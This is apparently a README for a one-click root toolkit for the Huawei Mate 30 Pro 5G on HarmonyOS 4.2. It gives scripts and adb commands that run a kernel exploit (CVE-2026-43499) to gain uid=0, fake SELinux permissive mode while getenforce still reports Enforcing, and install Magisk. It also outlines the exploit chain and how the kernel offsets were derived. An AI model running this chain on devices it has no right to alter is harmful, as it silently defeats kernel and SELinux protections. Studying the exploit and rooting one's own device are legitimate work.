# LIO-AN00 One-Click Root Toolkit

> **HUAWEI Mate 30 Pro 5G (LIO-AN00) · HarmonyOS 4.2.0.136 · Linux 5.10.43 · aarch64**
> 基于 [CVE-2026-43499](https://github.com/Linuxoid-cn/CVE-2026-43499-Poc-Analysis) 的内核提权适配 + Magisk live 安装

<p align="center">
  <b>一键提权 · uid=0 · SELinux permissive · Magisk · su</b>
</p>

---

## 这是什么

给 **华为 Mate 30 Pro 5G（LIO-AN00）** 做的一套完整 root 工具链：

- **一键提权到 uid=0**（内核漏洞利用，无需解锁 bootloader、不需要 root 权限起手）
- **SELinux 行为层 permissive**（伪造 policydb，MAC 全放行；`getenforce` 仍显示 Enforcing，属设计如此）
- **自动安装 Magisk 31.1**（live 安装到 tmpfs，不改 boot.img、不写系统分区）
- **`su` 可用**，可命令行安装模块
- **Linux + Windows 均有脚本**，全程只用普通 `adb shell`，**不需要 `adb root`**

## 设备与系统（适配基线）

| 项 | 值 |
|---|---|
| 机型 | HUAWEI Mate 30 Pro 5G（**LIO-AN00** / `HWLIO`） |
| SoC | Kirin 990 5G（arm64） |
| 系统 | HarmonyOS 4.2.0.136（`104.2.0.136C00`，Android 12 / API 31） |
| 内核 | **Linux 5.10.43** aarch64，构建于 `Tue Sep 30 15:31:36 CST 2025` |
| 构建主机 | Linux（bash+make）或 Windows 10/11 |
| 需要 | 已解锁屏幕、已开 USB 调试 |
| **不需要** | root、解锁 bootloader、TWRP |

> 5G 与 4G（LIO-AL00）是**两个不同的内核 build**，偏移不通用。
> 本仓库默认目标是 5G；4G 见文末「其它机型」。

## 使用

### Linux（推荐）

```bash
# 一键：提权 + 装 Magisk（失败自动重启重试，最多 3 轮）
bash repro/linux/oneclick_an00.sh 3
```

脚本会自己推送 payload、跑 exploit、检查判据、失败重启重试，成功后装 Magisk 并授权。

### 备份字库（root 之后，可选但强烈建议）

```bash
# 关键分区：IMEI / 基带 / 设备身份 / 安全固件（约 0.5 GiB，1 分钟）
bash repro/linux/backup_flash.sh critical

# 全部物理分区，userdata 除外（约 9.7 GiB）
bash repro/linux/backup_flash.sh all

# 只看清单，不备份
bash repro/linux/backup_flash.sh list
```

产物在 `work/flash_backup/LIO-AN00_<时间戳>/`，每个分区一个 `.img` +
`manifest.tsv`（大小 / md5 / sha256）+ `README-恢复说明.txt`。
详见 [docs/字库备份.md](docs/字库备份.md)。

### Windows

| 脚本 | 作用 |
|---|---|
| `repro/一键root.bat` | 提权 + 装 Magisk（自动重试，日志在 `logs\oneclick_*.log`） |
| `repro/模块加载器.bat` | 拖入模块 zip 安装 |
| `repro/soft_reboot.bat` | 软重启（Magisk 不丢） |
| `repro/00_check.bat` | 查看设备 / root / Magisk / 模块状态 |
| `repro/10_root.bat <命令>` | 以 root 执行一条命令，例如 `10_root.bat id` |

### 手动（了解原理 / 排障时用）

```bash
adb push lion-port/build/LIO-AN00/bin/cve-2026-43499 /data/local/tmp/cve.so
adb push repro/bin/hu /data/local/tmp/hu
adb shell 'chmod 755 /data/local/tmp/cve.so /data/local/tmp/hu'
adb shell 'rm -f /data/local/tmp/.cve_miscfops_poison'

adb shell 'cd /data/local/tmp && LD_PRELOAD=/data/local/tmp/cve.so EXP_LOG=1 ROOTSVC=1 \
  SVC_SID=73 SVC_FINAL_INIT=1 SVC_CTX_NAME=off EXPLOIT_ATTEMPTS=8 SVC_PERM=1 \
  SKIP_CGROUP=1 SKIP_HU=1 NO_KEEPER=1 /system/bin/true'

adb shell '/data/local/tmp/hu -c id'        # uid=0(root)
```

### 成功判据

```
adb shell '/data/local/tmp/hu -c id'
# uid=0(root) gid=0(root) groups=0(root),1000(system),2000(shell)

adb shell 'su -c id'
# uid=0(root) gid=0(root) groups=0(root),1000(system),2000(shell)

adb shell 'su -c "magisk -v"'
# 31.1:MAGISK:R

# permissive 的唯一可靠判据（不要看 getenforce）
adb shell '/data/local/tmp/hu -c "mkdir -p /data/local/tmp/m; mount -t tmpfs none /data/local/tmp/m && echo MOUNT_OK"'
# MOUNT_OK
```

## 实机验证状态（LIO-AN00 / 4.2.0.136）

| 功能 | 状态 | 证据 |
|---|---|---|
| KASLR 泄漏 | ✅ | `slide-kaslr-ok base=0x…` |
| 内核提权 uid=0 | ✅ | `hvc3: redirect live (nprim=3816)` + `root=1` + `exploit completed` |
| SELinux permissive | ✅ | `mount -t tmpfs` = `MOUNT_OK`、`CapEff=000001ffffffffff` |
| root shell（hu） | ✅ | `hu -c id` = uid=0 |
| Magisk 31.1 live 安装 | ✅ | `magiskd` 运行、`magisk -v` = `31.1:MAGISK:R` |
| Magisk `su` | ✅ | `su -c id` = uid=0 |
| 短期稳定性 | ✅ | 提权 + Magisk 同时在线，45s 浸泡 uptime 正常、`system_server` 未重启 |
| Zygisk | ❌ **禁用** | 开启后 magiskd 注入 zygote 会卡死整机（见已知限制 2） |
| Magisk 管理器 | ⚠️ 未复测 | 曾因 `zygisk=1` 残留卡死；残留已清，建议先用 CLI |

## 已知限制

1. **重启后失效**：Magisk 是 live 安装（tmpfs），每次开机需重跑一次一键脚本。管理器 APK、`/data/adb/magisk`、模块文件会保留。
2. **Zygisk 必须保持关闭** ★
   `/data/adb/magisk.db` 里若残留 `zygisk=1`，magiskd 每次启动都会去注入 zygote，在本方案的 fake-policydb 环境下会把整机卡死（实测两次）。
   装完 Magisk 后确认：
   ```bash
   adb shell 'su -c "magisk --sqlite \"SELECT * FROM settings\""'   # 必须是 zygisk|0
   ```
   要改的话把 db 拷出用 `sqlite3` 改后回写（`docs/AN00-适配分析.md` §10.4 有步骤）。
3. **Magisk 管理器建议少开**：它一打开会做列模块 / 检查更新 / 请求 su 等一串操作，是本方案里最容易触发卡死的入口。`su` + `magisk --install-module` 的 CLI 完全够用。
4. **`magiskpolicy --live` 被跳过**：本方案把 `selinux_state.policy` 指向伪造 policydb，与它冲突（会让 init SIGSEGV）。跳过不影响 `su` / 模块。
5. **exploit 成功率非 100%**：单轮约 30~50%（瓶颈是 KernelSnitch 侧信道 + exp64 页保持），脚本默认重启重试 3 轮。连续失败 3 轮请冷却 10~15 分钟（设备疲劳）。
6. **失败后必须重启**：`misc_fops` 可能停在坏值，同 boot 内任何进程打开 `/dev/ashmem` 都会崩。脚本会在失败后自动重启。
7. **KernelSU 不可用**：本机内核 **无 `CONFIG_KPROBES`**，SukiSU/KernelSU-Next 官方 LKM 依赖 kprobe → 加载失败；LSM 版 `.ko` 能加载但 uapi 与可用 `ksud` 不匹配。要用 KSU 只能拿源码改成 LSM hook 模式自行编译。

## 工作原理（简述）

```
1) KernelSnitch 侧信道泄漏 KASLR slide + 一个 order-3 mm_struct 页
2) exp64 子进程用 futex/PI 链的 rb_erase 副作用完成一次 8 字节写
   -> ashmem_misc.fops := fake_fops（payload 页里的伪造函数表）
3) 打开 ashmem 得到 configfs 任意读写通道（16MB 块寻址）
4) fk3: fork+unshare(CLONE_NEWUSER) 造 cred，父进程改成 uid=0/全 caps/user_ns=init
5) hvc3: 伪造 selinux_policy（sidtab 用真的 + policydb 头副本 + permissive_map 全 1）
   -> 全系统 permissive（getenforce 仍显示 Enforcing，属设计如此）
6) relay 常驻 + 部署 hu 客户端 -> 任意进程 `hu -c/-f` 即以 root 执行
7) 借这个 root 跑 Magisk 官方 avd_setup.sh 的 43499 移植版（live 安装）
```

## 5G 的偏移是怎么来的

4G 的偏移表在 5G 上**整体不可用**（两个 build），所以 5G 的 60+ 项偏移全部重新推导：

```
固件 update_full_base.zip (5.33 GiB)
  → UPDATE.APP → BOOT.img (ANDROID!, kernel_addr=0x80000)
  → kernel (gzip) → arm64 Image (73,217,300 B)
  → vmlinux-to-elf → 206,417 个符号
  → tools/gen_target.py → target.h
```

归属验证是三重交叉的：

1. `uname -v` 串与设备 `/proc/version` 逐字相同（clang 12.0.7 / r416183b1 / 7485623）；
2. `worker_thread = 0x1028b0`、`rcu_gp_kthread = 0x1e2940`，与真机 **3373 条** `sched_blocked_reason` trace 反解值完全一致；
3. `init_task.comm="swapper"`、`init_task.cred=init_cred`、`init_cred.user_ns=init_user_ns`、`ashmem_fops` 表里 7 个 CFI 桩与 `*.cfi_jt` 符号逐位相同。

工具（换固件/换机型可复用）：

| 工具 | 作用 |
|---|---|
| [`tools/trace_probe.py`](tools/trace_probe.py) | tracefs 采集 + 符号表校验：**零写入**判定一份偏移表是否属于这台机器的内核 |
| [`tools/gen_target.py`](tools/gen_target.py) | 从 `/proc/kallsyms` 或 vmlinux 生成 `target.h` 的符号偏移 |

细节见 [`docs/AN00-适配分析.md`](docs/AN00-适配分析.md) 与
[`lion-port/src/targets/LIO-AN00/README.md`](lion-port/src/targets/LIO-AN00/README.md)。

## 目录结构

```
.
├── repro/                    复现包（脚本 + 二进制 + 文档）
│   ├── linux/                Linux 脚本（oneclick_an00.sh 等）
│   ├── 一键root.bat          提权 + Magisk（Windows 主入口）
│   ├── 模块加载器.bat        拖拽安装模块
│   ├── soft_reboot.bat       软重启
│   ├── 00_check.bat          状态检查
│   ├── 10_root.bat           root 命令
│   ├── bin/                  payload（exploit / hu / Magisk payload / APK）
│   ├── src/                  可复用源码
│   ├── ENV.md                环境变量总表
│   ├── HU_PROTOCOL.md        root 通道协议 + Python/Node 客户端示例
│   └── VERIFIED.md           逐项验证记录
├── lion-port/                移植工程源码（C）
│   ├── src/targets/LIO-AN00/ 5G 目标（默认；偏移由固件镜像推导）
│   ├── src/targets/LIO-AL00/ 4G 目标（参考实现）
│   ├── Makefile              Linux 构建：make PROJECT=LIO-AN00
│   └── build_all.bat         Windows 构建（需 Android NDK）
├── tools/                    移植工具（trace_probe / gen_target）
└── docs/                     踩坑总记录 / AN00 适配分析
```

## 从源码构建

需要 **Android NDK**（r27c / r29 均可，`aarch64-linux-android35-clang`）：

```bash
make -C lion-port PROJECT=LIO-AN00 NDK_ROOT=/path/to/android-ndk-r29
# 产物: lion-port/build/LIO-AN00/bin/{cve-2026-43499, cve-exp64, hu}
```

Windows：

```bat
cd lion-port
set ANDROID_NDK_HOME=C:\android-ndk-r29
build_all.bat
```

> exp64 必须用 `-static`（`EXP_NOSTATICPIE`）：Kirin 990 / HarmonyOS 4 的 bionic loader
> 对 `-static-pie` 会在 `main()` 之前 SIGSEGV。Makefile 已按 `PROJECT` 自动处理。

## 其它机型

| 机型 | 支持 | 说明 |
|---|---|---|
| **LIO-AN00**（Mate 30 Pro 5G） | ✅ 本仓库默认目标 | 4.2.0.136，偏移由固件镜像推导 + 真机验证 |
| LIO-AL00（Mate 30 Pro 4G） | ✅ 保留 | 目标目录 `lion-port/src/targets/LIO-AL00/`，构建 `make PROJECT=LIO-AL00`；4G 的痕迹（`.bat` 里的模型名等）以 5G 为准 |
| 其它 Kirin 990 / 5.10.43 | ❓ 未验证 | 偏移随 build 变，按 `docs/AN00-适配分析.md` §2 的方法先校验再上机 |

## 免责声明

> 本项目**仅用于安全研究、漏洞分析与自有设备的学习测试**。
> 未经授权对他人设备实施提权、入侵或破坏可能违反法律法规，后果自负。
> 作者不对任何滥用或由此产生的损失负责。使用前请确认你拥有该设备的合法处置权。

## 致谢

### 一、上游框架与漏洞分析

| 项目 / 作者 | 贡献 |
|---|---|
| **[IonStack-HW](https://github.com/qwe28256/IonStack-HW)**（qwe28256） | **本移植的直接上游**。DAC + MAC 全放行框架，整个 exploit 链路（KernelSnitch 侧信道 → exp64 写原语 → configfs 任意读写 → fk3 cred 接管 → hvc3 SELinux 伪装 → relay/hu）都源于此 |
| **[Hagisk](https://github.com/qwe28256/Hagisk)**（qwe28256） | 基于 Magisk 二次开发的 **HUAWEI 设备 suu daemon** 项目。其设计帮助确认了「华为机型应走 Magisk 路线」 |
| **[IonStack-EBG](https://github.com/WM-BT/IonStack-EBG)** / **[oxf-an10-port](https://github.com/jacket98/oxf-an10-port)** | 同内核族（Kirin 990 / 5.10.43）的其它机型移植；5G 偏移的比对与「偏移随 build 漂移」的方法论参考 |
| **[lyydm](https://github.com/lyydm)**（酷安「飞奔的手机」） | 提供部分思路与源码参考 |
| **[Linuxoid-cn/CVE-2026-43499-Poc-Analysis](https://github.com/Linuxoid-cn/CVE-2026-43499-Poc-Analysis)** | 漏洞公开分析与 PoC |
| **[x-spy/CVE-2026-43499-popsicle](https://github.com/x-spy/CVE-2026-43499-popsicle)** | 同漏洞的另一套适配实现，交叉参考 |
| **[Colorful-glassblock/duchamp-root](https://github.com/Colorful-glassblock/duchamp-root)** | 同漏洞的另一套适配实现 |
| **[woshimaniubi8/CVE-2026-43499-root-KernelSU](https://github.com/woshimaniubi8/CVE-2026-43499-root-KernelSU)** | 内嵌 ksud 的 KernelSU 集成思路。据此完整验证了 **KSU 在 LIO 上不可行**（缺 `CONFIG_KPROBES` + uapi 不匹配） |

### 二、管理器与组件

| 项目 / 作者 | 贡献 |
|---|---|
| **[topjohnwu/Magisk](https://github.com/topjohnwu/Magisk)**（John Wu） | `magisk-43499-device.sh` 移植自官方 v31.1 的 `scripts/avd_setup.sh`；本项目分发其 arm64 二进制与管理器 APK |
| **[Winkmoon](https://github.com/Winkmoon)** | 提供 `magisk-43499-device.sh`（Magisk live 安装脚本的 43499 移植版），让「已有 root 的调试机」能临时装上 Magisk |

### 三、其它

- **Android NDK / LLVM clang** 工具链 —— 交叉编译 exploit 本体
- **vmlinux-to-elf** —— 从固件 kernel 镜像恢复 kallsyms
- **华为 HarmonyOS 4.2.0.136 固件**（研究目标，未做任何分发）

---

> 说明：本仓库**不包含**任何华为固件或闭源代码；分发的 Magisk 组件遵循 GPL-3.0；
> exploit 代码仅供安全研究，详见文末免责声明。

## License

**GPL-3.0**（因为分发了 Magisk 的二进制组件，必须沿用 GPL-3.0）。详见 [LICENSE](LICENSE)。
